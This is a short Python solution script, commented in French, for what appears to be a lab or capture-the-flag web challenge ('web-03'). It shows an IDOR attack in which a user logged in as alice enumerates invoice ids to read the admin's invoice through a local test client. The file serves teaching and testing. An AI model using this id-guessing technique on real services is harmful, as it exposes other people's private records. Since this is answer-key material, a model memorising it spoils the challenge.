"""Solution web-03 : IDOR. Authentifié en tant qu'alice, on lit la facture admin."""
from app import app

client = app.test_client()
headers = {"X-Auth-Token": "alice-token"}

print("Sa propre facture :", client.get("/facture?id=1001", headers=headers).get_data(as_text=True))

# On devine/énumère d'autres identifiants de facture
print("Facture d'autrui  :", client.get("/facture?id=1337", headers=headers).get_data(as_text=True))
